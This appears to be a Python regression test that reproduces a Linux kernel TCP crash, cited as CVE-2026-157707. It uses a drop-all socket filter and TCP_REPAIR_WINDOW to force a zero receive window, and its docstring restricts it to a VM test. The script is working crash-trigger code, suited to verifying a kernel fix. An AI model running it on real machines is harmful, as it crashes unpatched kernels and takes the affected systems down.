"""Reaches tcp_rcvbuf_grow() with an initial window of zero (CVE-2026-157707).

CRASHES a kernel without the fix: only for the VM test. The SYN-ACK is held
off by a socket filter while TCP_REPAIR_WINDOW sets the window to 0.
"""

import ctypes
import socket
import struct
import threading
import time

TCP_REPAIR, TCP_REPAIR_WINDOW = 19, 29
ON, OFF_NO_WP = 1, -1
SO_ATTACH_FILTER, SO_DETACH_FILTER = 26, 27
SIZE = 48000


def serve(listener):
    conn, _ = listener.accept()
    for _ in range(20):
        conn.sendall(b"x" * SIZE)
        time.sleep(0.01)
    conn.close()


listener = socket.create_server(("127.0.0.1", 0))
threading.Thread(target=serve, args=(listener,), daemon=True).start()

client = socket.socket()
drop_all = ctypes.create_string_buffer(struct.pack("HBBI", 0x06, 0, 0, 0))
client.setsockopt(socket.SOL_SOCKET, SO_ATTACH_FILTER, struct.pack("HxxxxxxP", 1, ctypes.addressof(drop_all)))
client.setblocking(False)
client.connect_ex(listener.getsockname())
client.setsockopt(socket.IPPROTO_TCP, TCP_REPAIR, ON)
client.setsockopt(socket.IPPROTO_TCP, TCP_REPAIR_WINDOW, struct.pack("5I", 0, 0, 0, 0, 0))
client.setsockopt(socket.IPPROTO_TCP, TCP_REPAIR, OFF_NO_WP)
client.setsockopt(socket.SOL_SOCKET, SO_DETACH_FILTER, 0)
client.settimeout(60)

got = 0
while data := client.recv(SIZE):
    got += len(data)
assert got == 20 * SIZE, got
print("survived")
